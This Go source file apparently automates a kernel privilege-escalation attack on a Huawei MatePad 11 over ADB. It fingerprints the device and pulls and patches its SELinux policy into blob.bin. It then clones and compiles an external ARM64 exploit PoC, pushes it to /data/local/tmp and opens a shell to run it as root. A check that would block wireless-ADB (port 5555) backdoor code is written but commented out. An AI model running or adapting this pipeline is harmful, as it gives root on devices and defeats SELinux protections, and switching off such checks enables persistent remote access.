package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
)

const (
	defaultRepoURL        = "https://github.com/natsuu233/GhostLock-MatePad11.git"
	defaultRepoCommit     = "8c7e46b"
	defaultAndroidAPI     = "android-34"
	defaultAndroidABI     = "arm64-v8a"
	defaultCMakeBuildType = "Debug"
)

type rootFlowOptions struct {
	Device            adbDevice
	RepoURL           string
	RepoCommit        string
	RepoDir           string
	CMakeExe          string
	NinjaExe          string
	NDKDir            string
	BuildDir          string
	RemoteDir         string
	ExpectedModel     string
	ExpectedVersion   string
	ExpectedKernelSub string
}

func runRootEscalationFlow(ctx context.Context, opts rootFlowOptions, logf func(string)) error {
	if opts.Device.serial == "" || opts.Device.state != "device" {
		return errors.New("请先选择一台处于已授权（device）状态的 ADB 设备。")
	}

	adb, err := findADB()
	if err != nil {
		return err
	}

	if strings.TrimSpace(opts.BuildDir) == "" {
		opts.BuildDir = filepath.Join(".", "build")
	}
	if strings.TrimSpace(opts.RepoURL) == "" {
		opts.RepoURL = defaultRepoURL
	}
	if strings.TrimSpace(opts.RepoCommit) == "" {
		opts.RepoCommit = defaultRepoCommit
	}
	if strings.TrimSpace(opts.RepoDir) == "" {
		opts.RepoDir = filepath.Join(opts.BuildDir, "GhostLock-MatePad11")
	}
	if strings.TrimSpace(opts.RemoteDir) == "" {
		opts.RemoteDir = "/data/local/tmp"
	}

	logf("[1/5] 校验设备型号、系统版本、内核版本与 CONFIG_FUTEX_PI...")
	if err := checkTargetCompat(ctx, adb, opts); err != nil {
		return err
	}

	if err := os.MkdirAll(opts.BuildDir, 0o755); err != nil {
		return fmt.Errorf("创建本地构建目录失败: %w", err)
	}

	sepolicyLocal := filepath.Join(opts.BuildDir, "device_policy.bin")
	blobLocal := filepath.Join(opts.BuildDir, "blob.bin")

	logf("[2/5] 导出 SELinux 策略并生成 blob.bin...")
	if err := exportAndBuildBlob(ctx, adb, opts, sepolicyLocal, blobLocal, logf); err != nil {
		return err
	}

	logf(fmt.Sprintf("[3/5] 克隆仓库 (%s @ %s) 并编译 ARM64 PoC...", opts.RepoCommit, defaultAndroidABI))
	builtPocPath, err := cloneAndCompileArm64Poc(ctx, opts, logf)
	if err != nil {
		return err
	}

	logf(fmt.Sprintf("[4/5] 推送 poc 与 blob.bin 至设备 %s...", opts.RemoteDir))
	if err := pushToDevice(ctx, adb, opts, builtPocPath, blobLocal); err != nil {
		return err
	}

	logf(fmt.Sprintf("[5/5] 启动交互式 ADB shell 执行 ROOTSHELL=1 %s/poc...", opts.RemoteDir))
	if err := openInteractiveRootShell(adb, opts); err != nil {
		return err
	}

	logf("交互式 ADB shell 已启动。在平板 shell 内执行 `ROOTSHELL=1 /data/local/tmp/poc`，成功后执行 `id` 与 `getenforce` 验证。")
	return nil
}

func checkTargetCompat(ctx context.Context, adb string, opts rootFlowOptions) error {
	query := func(shellCmd string) (string, error) {
		args := append(opts.Device.selectorArgs(), "shell", shellCmd)
		return runADB(ctx, adb, args...)
	}

	model, err := query("getprop ro.product.model")
	if err != nil {
		return fmt.Errorf("读取设备型号失败: %w", err)
	}
	name, _ := query("getprop ro.product.name")
	harmonyVer, _ := query("getprop hw_sc.build.platform.version")
	displayID, _ := query("getprop ro.build.display.id")
	kernelVer, err := query("uname -r")
	if err != nil {
		return fmt.Errorf("读取内核版本失败: %w", err)
	}
	futexPI, _ := query("sh -c 'zcat /proc/config.gz 2>/dev/null | grep CONFIG_FUTEX_PI || true'")

	if opts.ExpectedModel != "" && !strings.Contains(model, opts.ExpectedModel) && !strings.Contains(name, opts.ExpectedModel) {
		return fmt.Errorf("设备型号不匹配：期望 %s，实际为 %q", opts.ExpectedModel, model)
	}
	if opts.ExpectedVersion != "" && !strings.Contains(harmonyVer, opts.ExpectedVersion) && !strings.Contains(displayID, opts.ExpectedVersion) {
		return fmt.Errorf("系统版本不匹配：期望包含 %s，实际版本=%q 构建号=%q", opts.ExpectedVersion, harmonyVer, displayID)
	}
	if opts.ExpectedKernelSub != "" && !strings.Contains(kernelVer, opts.ExpectedKernelSub) {
		return fmt.Errorf("内核版本不匹配：期望包含 %s，实际为 %q", opts.ExpectedKernelSub, kernelVer)
	}
	if strings.Contains(futexPI, "CONFIG_FUTEX_PI") && !strings.Contains(futexPI, "CONFIG_FUTEX_PI=y") {
		return fmt.Errorf("内核未启用 CONFIG_FUTEX_PI=y（当前为 %q）", strings.TrimSpace(futexPI))
	}
	return nil
}

func exportAndBuildBlob(ctx context.Context, adb string, opts rootFlowOptions, sepolicyLocal, blobLocal string, logf func(string)) error {
	pullArgs := append(opts.Device.selectorArgs(), "pull", "/sys/fs/selinux/policy", sepolicyLocal)
	if _, err := runADB(ctx, adb, pullArgs...); err != nil {
		fallbackArgs := append(opts.Device.selectorArgs(), "pull", "/sepolicy", sepolicyLocal)
		if _, err2 := runADB(ctx, adb, fallbackArgs...); err2 != nil {
			return fmt.Errorf("导出 SELinux 策略失败（/sys/fs/selinux/policy 与 /sepolicy 均不可读）: %w", err)
		}
	}
	logf("已导出策略至: " + sepolicyLocal)

	rawPolicy, err := os.ReadFile(sepolicyLocal)
	if err != nil {
		return fmt.Errorf("读取导出的 SELinux 策略失败: %w", err)
	}
	blobData, err := PatchPolicyAllPrimary(rawPolicy)
	if err != nil {
		return fmt.Errorf("生成 blob.bin 失败: %w", err)
	}
	if err := os.WriteFile(blobLocal, blobData, 0o644); err != nil {
		return fmt.Errorf("写入 %s 失败: %w", blobLocal, err)
	}

	info, err := os.Stat(blobLocal)
	if err != nil || info.Size() == 0 {
		return fmt.Errorf("blob.bin 不存在或为空: %s", blobLocal)
	}
	sum, err := sha256Hex(blobLocal)
	if err != nil {
		return err
	}
	logf(fmt.Sprintf("blob.bin 就绪 (%d bytes, sha256=%s)", info.Size(), sum[:16]))
	return nil
}

func runHiddenCommand(ctx context.Context, exe string, args ...string) (string, error) {
	cmd := exec.CommandContext(ctx, exe, args...)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	cmd.WaitDelay = time.Second
	var out bytes.Buffer
	cmd.Stdout = &out
	cmd.Stderr = &out
	if err := cmd.Run(); err != nil {
		detail := strings.TrimSpace(out.String())
		if detail != "" {
			return "", fmt.Errorf("%s 执行失败: %w\n%s", filepath.Base(exe), err, detail)
		}
		return "", fmt.Errorf("%s 执行失败: %w", filepath.Base(exe), err)
	}
	return strings.TrimSpace(out.String()), nil
}

func ensureRepoAtCommit(ctx context.Context, repoURL, commit, repoDir string, logf func(string)) error {
	gitExe, err := exec.LookPath("git")
	if err != nil {
		return errors.New("未找到 git，请先安装 Git 并加入 PATH。")
	}

	if _, err := os.Stat(filepath.Join(repoDir, ".git")); err == nil {
		headOut, err := runHiddenCommand(ctx, gitExe, "-C", repoDir, "rev-parse", "HEAD")
		if err == nil && strings.HasPrefix(strings.ToLower(headOut), strings.ToLower(commit)) {
			logf("本地仓库已在提交 " + commit + "，复用现有目录: " + repoDir)
			return nil
		}
		if err := os.RemoveAll(repoDir); err != nil {
			return fmt.Errorf("清理旧仓库目录失败: %w", err)
		}
	}

	logf("正在克隆 " + repoURL + " ...")
	if _, err := runHiddenCommand(ctx, gitExe, "clone", repoURL, repoDir); err != nil {
		return err
	}

	logf("正在检出提交 " + commit + " ...")
	if _, err := runHiddenCommand(ctx, gitExe, "-C", repoDir, "checkout", commit); err != nil {
		return err
	}

	headOut, err := runHiddenCommand(ctx, gitExe, "-C", repoDir, "rev-parse", "--short", "HEAD")
	if err != nil || !strings.HasPrefix(strings.ToLower(headOut), strings.ToLower(commit)) {
		return fmt.Errorf("检出提交 %s 后校验失败（当前 HEAD=%q）", commit, headOut)
	}
	logf("已检出提交 " + headOut)
	return nil
}

func checkRepoNoWirelessADB(repoDir string) error {
	var blockedErr error
	err := filepath.WalkDir(repoDir, func(path string, d fs.DirEntry, walkErr error) error {
		if walkErr != nil {
			return walkErr
		}
		if d.IsDir() {
			if d.Name() == ".git" || d.Name() == "build-ninja" {
				return filepath.SkipDir
			}
			return nil
		}
		ext := strings.ToLower(filepath.Ext(path))
		switch ext {
		case ".c", ".cc", ".cpp", ".cxx", ".h", ".hpp", ".sh", ".py":
		default:
			return nil
		}
		data, readErr := os.ReadFile(path)
		if readErr != nil {
			return nil
		}
		text := string(data)
		if strings.Contains(text, "persist.adb.tcp.port") && strings.Contains(text, "5555") {
			blockedErr = fmt.Errorf("检测到 %s 仍包含 persist.adb.tcp.port 5555 无线 ADB 代码，已阻止编译", path)
			return filepath.SkipAll
		}
		return nil
	})
	if err != nil && !errors.Is(err, filepath.SkipAll) {
		return fmt.Errorf("扫描仓库目录失败: %w", err)
	}
	return blockedErr
}

func collectAndroidSDKRoots() []string {
	var roots []string
	add := func(p string) {
		p = strings.TrimSpace(p)
		if p == "" {
			return
		}
		for _, existing := range roots {
			if strings.EqualFold(existing, p) {
				return
			}
		}
		roots = append(roots, p)
	}

	add(os.Getenv("ANDROID_HOME"))
	add(os.Getenv("ANDROID_SDK_ROOT"))

	ndkEnv := strings.TrimSpace(os.Getenv("ANDROID_NDK_HOME"))
	if ndkEnv == "" {
		ndkEnv = strings.TrimSpace(os.Getenv("ANDROID_NDK_ROOT"))
	}
	if ndkEnv != "" {
		add(filepath.Dir(filepath.Dir(ndkEnv)))
	}

	if localAppData := strings.TrimSpace(os.Getenv("LOCALAPPDATA")); localAppData != "" {
		add(filepath.Join(localAppData, "Android", "Sdk"))
	}
	if userProfile := strings.TrimSpace(os.Getenv("USERPROFILE")); userProfile != "" {
		add(filepath.Join(userProfile, "AppData", "Local", "Android", "Sdk"))
	}
	return roots
}

func resolveNDKDir(configured string) string {
	if p := strings.TrimSpace(configured); p != "" {
		return p
	}
	for _, envKey := range []string{"ANDROID_NDK_HOME", "ANDROID_NDK_ROOT"} {
		if v := strings.TrimSpace(os.Getenv(envKey)); v != "" {
			return v
		}
	}
	for _, sdkRoot := range collectAndroidSDKRoots() {
		ndkBase := filepath.Join(sdkRoot, "ndk")
		entries, err := os.ReadDir(ndkBase)
		if err != nil {
			continue
		}
		for i := len(entries) - 1; i >= 0; i-- {
			if !entries[i].IsDir() {
				continue
			}
			cand := filepath.Join(ndkBase, entries[i].Name())
			tf := filepath.Join(cand, "build", "cmake", "android.toolchain.cmake")
			if _, err := os.Stat(tf); err == nil {
				return cand
			}
		}
	}
	return ""
}

func resolveNDK(configured string) (string, string, error) {
	ndkDir := resolveNDKDir(configured)
	var sdkRoot string
	if roots := collectAndroidSDKRoots(); len(roots) > 0 {
		sdkRoot = roots[0]
	}
	if ndkDir == "" {
		return "", sdkRoot, errors.New("未自动找到 Android NDK，请在界面填写 NDK 路径或设置 ANDROID_NDK_HOME。")
	}
	toolchainFile := filepath.Join(ndkDir, "build", "cmake", "android.toolchain.cmake")
	if _, err := os.Stat(toolchainFile); err != nil {
		return "", sdkRoot, fmt.Errorf("未找到 NDK toolchain: %s", toolchainFile)
	}
	return toolchainFile, sdkRoot, nil
}

func resolveCMake(configured string) (string, error) {
	if p := strings.TrimSpace(configured); p != "" {
		if _, err := os.Stat(p); err == nil {
			return p, nil
		}
		return "", fmt.Errorf("指定的 CMake 不存在: %s", p)
	}
	if p, err := exec.LookPath("cmake"); err == nil {
		return p, nil
	}
	for _, sdkRoot := range collectAndroidSDKRoots() {
		cmakeBase := filepath.Join(sdkRoot, "cmake")
		entries, err := os.ReadDir(cmakeBase)
		if err != nil {
			continue
		}
		for i := len(entries) - 1; i >= 0; i-- {
			if !entries[i].IsDir() {
				continue
			}
			cand := filepath.Join(cmakeBase, entries[i].Name(), "bin", "cmake.exe")
			if _, err := os.Stat(cand); err == nil {
				return cand, nil
			}
		}
	}
	for _, cand := range []string{
		`C:\Program Files\CMake\bin\cmake.exe`,
		`C:\Program Files (x86)\CMake\bin\cmake.exe`,
	} {
		if _, err := os.Stat(cand); err == nil {
			return cand, nil
		}
	}
	return "", errors.New("未自动找到 cmake，请将其加入 PATH 或在界面填写 CMake 路径。")
}

func resolveNinja(configured string, sdkRoot string) (string, error) {
	if p := strings.TrimSpace(configured); p != "" {
		if _, err := os.Stat(p); err == nil {
			return p, nil
		}
		return "", fmt.Errorf("指定的 Ninja 不存在: %s", p)
	}
	if p, err := exec.LookPath("ninja"); err == nil {
		return p, nil
	}
	roots := collectAndroidSDKRoots()
	if sdkRoot != "" {
		roots = append([]string{sdkRoot}, roots...)
	}
	for _, root := range roots {
		cmakeBase := filepath.Join(root, "cmake")
		entries, err := os.ReadDir(cmakeBase)
		if err != nil {
			continue
		}
		for i := len(entries) - 1; i >= 0; i-- {
			if !entries[i].IsDir() {
				continue
			}
			cand := filepath.Join(cmakeBase, entries[i].Name(), "bin", "ninja.exe")
			if _, err := os.Stat(cand); err == nil {
				return cand, nil
			}
		}
	}
	return "", errors.New("未自动找到 ninja，请将其加入 PATH 或在界面填写 Ninja 路径。")
}

func addPocCandidate(candidates *[]string, seen map[string]struct{}, path string) {
	path = strings.TrimSpace(path)
	if path == "" {
		return
	}
	key := strings.ToLower(filepath.Clean(path))
	if _, ok := seen[key]; ok {
		return
	}
	seen[key] = struct{}{}
	*candidates = append(*candidates, path)
}

func cmakeOutputPath(rawPath string, ninjaBuildDir string) string {
	rawPath = filepath.FromSlash(strings.TrimSpace(rawPath))
	if rawPath == "" {
		return ""
	}
	if filepath.VolumeName(rawPath) != "" {
		return filepath.Clean(rawPath)
	}
	if strings.HasPrefix(rawPath, string(filepath.Separator)) {
		if volume := filepath.VolumeName(ninjaBuildDir); volume != "" {
			return filepath.Clean(volume + rawPath)
		}
		return filepath.Clean(rawPath)
	}
	return filepath.Join(ninjaBuildDir, rawPath)
}

func readNinjaPocOutputs(ninjaBuildDir string) []string {
	data, err := os.ReadFile(filepath.Join(ninjaBuildDir, "build.ninja"))
	if err != nil {
		return nil
	}

	var outputs []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "build ") {
			continue
		}
		target := strings.TrimSpace(strings.TrimPrefix(line, "build "))
		if colon := strings.IndexByte(target, ':'); colon >= 0 {
			target = strings.TrimSpace(target[:colon])
		}
		if strings.EqualFold(filepath.Base(filepath.FromSlash(target)), "poc") {
			outputs = append(outputs, cmakeOutputPath(target, ninjaBuildDir))
		}
	}
	return outputs
}

func findBuiltPocBinary(ninjaBuildDir string, buildDir string) (string, error) {
	var candidates []string
	seen := make(map[string]struct{})
	add := func(path string) { addPocCandidate(&candidates, seen, path) }

	add(filepath.Join(ninjaBuildDir, "poc"))
	add(filepath.Join(ninjaBuildDir, "src", "poc"))
	add(filepath.Join(buildDir, "poc"))
	add(filepath.Join(buildDir, "ghostlock", "share", "poc"))
	if volume := filepath.VolumeName(ninjaBuildDir); volume != "" {
		add(filepath.Join(volume+string(filepath.Separator), "ghostlock", "share", "poc"))
	}
	for _, home := range []string{os.Getenv("HOME"), os.Getenv("USERPROFILE")} {
		add(filepath.Join(home, "ghostlock", "share", "poc"))
	}
	for _, path := range readNinjaPocOutputs(ninjaBuildDir) {
		add(path)
	}

	for _, c := range candidates {
		if info, err := os.Stat(c); err == nil && !info.IsDir() && info.Size() > 0 {
			return c, nil
		}
	}

	var found string
	_ = filepath.WalkDir(ninjaBuildDir, func(path string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || found != "" {
			return nil
		}
		if d.Name() == "poc" {
			if info, statErr := os.Stat(path); statErr == nil && info.Size() > 0 {
				found = path
				return filepath.SkipAll
			}
		}
		return nil
	})
	if found != "" {
		return found, nil
	}
	return "", fmt.Errorf("构建完成但未在 %s 下找到 poc 产物", ninjaBuildDir)
}

func stagePocBinary(sourcePath string, ninjaBuildDir string) (string, error) {
	targetPath := filepath.Join(ninjaBuildDir, "poc")
	if filepath.Clean(sourcePath) == filepath.Clean(targetPath) {
		return targetPath, nil
	}

	source, err := os.Open(sourcePath)
	if err != nil {
		return "", fmt.Errorf("打开 poc 构建产物失败: %w", err)
	}
	defer source.Close()

	temp, err := os.CreateTemp(ninjaBuildDir, ".poc-*")
	if err != nil {
		return "", fmt.Errorf("创建 poc 临时文件失败: %w", err)
	}
	tempPath := temp.Name()
	defer os.Remove(tempPath)

	if _, err := io.Copy(temp, source); err != nil {
		_ = temp.Close()
		return "", fmt.Errorf("复制 poc 构建产物失败: %w", err)
	}
	if err := temp.Close(); err != nil {
		return "", fmt.Errorf("关闭 poc 临时文件失败: %w", err)
	}
	if err := os.Chmod(tempPath, 0o755); err != nil {
		return "", fmt.Errorf("设置 poc 文件权限失败: %w", err)
	}
	if err := os.Remove(targetPath); err != nil && !os.IsNotExist(err) {
		return "", fmt.Errorf("替换旧 poc 产物失败: %w", err)
	}
	if err := os.Rename(tempPath, targetPath); err != nil {
		return "", fmt.Errorf("写入 poc 产物失败: %w", err)
	}
	return targetPath, nil
}

func cloneAndCompileArm64Poc(ctx context.Context, opts rootFlowOptions, logf func(string)) (string, error) {
	if err := ensureRepoAtCommit(ctx, opts.RepoURL, opts.RepoCommit, opts.RepoDir, logf); err != nil {
		return "", err
	}
	//if err := checkRepoNoWirelessADB(opts.RepoDir); err != nil {
	//	return "", err
	//}

	cmakeExe, err := resolveCMake(opts.CMakeExe)
	if err != nil {
		return "", err
	}
	toolchainFile, sdkRoot, err := resolveNDK(opts.NDKDir)
	if err != nil {
		return "", err
	}
	ninjaExe, err := resolveNinja(opts.NinjaExe, sdkRoot)
	if err != nil {
		return "", err
	}

	ninjaBuildDir := filepath.Join(opts.BuildDir, "build-ninja")
	configureArgs := []string{
		"-S", opts.RepoDir,
		"-B", ninjaBuildDir,
		"-G", "Ninja",
		"-DCMAKE_MAKE_PROGRAM=" + ninjaExe,
		"-DCMAKE_TOOLCHAIN_FILE=" + toolchainFile,
		"-DANDROID_ABI=" + defaultAndroidABI,
		"-DANDROID_PLATFORM=" + defaultAndroidAPI,
		"-DCMAKE_BUILD_TYPE=" + defaultCMakeBuildType,
	}

	logf("配置 CMake (arm64-v8a, android-34)...")
	if _, err := runHiddenCommand(ctx, cmakeExe, configureArgs...); err != nil {
		return "", err
	}

	logf("开始编译 ARM64 PoC...")
	if _, err := runHiddenCommand(ctx, cmakeExe, "--build", ninjaBuildDir, "-j", "4"); err != nil {
		return "", err
	}

	pocPath, err := findBuiltPocBinary(ninjaBuildDir, opts.BuildDir)
	if err != nil {
		return "", err
	}
	pocPath, err = stagePocBinary(pocPath, ninjaBuildDir)
	if err != nil {
		return "", err
	}
	info, _ := os.Stat(pocPath)
	logf(fmt.Sprintf("PoC 构建产物就绪: %s (%d bytes)", pocPath, info.Size()))
	return pocPath, nil
}

func pushToDevice(ctx context.Context, adb string, opts rootFlowOptions, localPoc, localBlob string) error {
	remotePoc := strings.TrimRight(opts.RemoteDir, "/") + "/poc"
	remoteBlob := strings.TrimRight(opts.RemoteDir, "/") + "/blob.bin"

	for _, pair := range [][2]string{
		{localPoc, remotePoc},
		{localBlob, remoteBlob},
	} {
		args := append(opts.Device.selectorArgs(), "push", pair[0], pair[1])
		if _, err := runADB(ctx, adb, args...); err != nil {
			return fmt.Errorf("推送 %s 至 %s 失败: %w", pair[0], pair[1], err)
		}
	}

	chmodArgs := append(opts.Device.selectorArgs(), "shell", "chmod", "755", remotePoc)
	if _, err := runADB(ctx, adb, chmodArgs...); err != nil {
		return fmt.Errorf("设置远端权限失败: %w", err)
	}
	return nil
}

func openInteractiveRootShell(adb string, opts rootFlowOptions) error {
	cmdArgs := []string{"/C", "start", "ADB Shell (MatePad 11)", "cmd.exe", "/K", adb}
	cmdArgs = append(cmdArgs, opts.Device.selectorArgs()...)
	cmdArgs = append(cmdArgs, "shell")
	cmd := exec.Command("cmd.exe", cmdArgs...)
	if err := cmd.Start(); err != nil {
		return fmt.Errorf("启动交互终端失败: %w", err)
	}
	return nil
}

func sha256Hex(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:]), nil
}
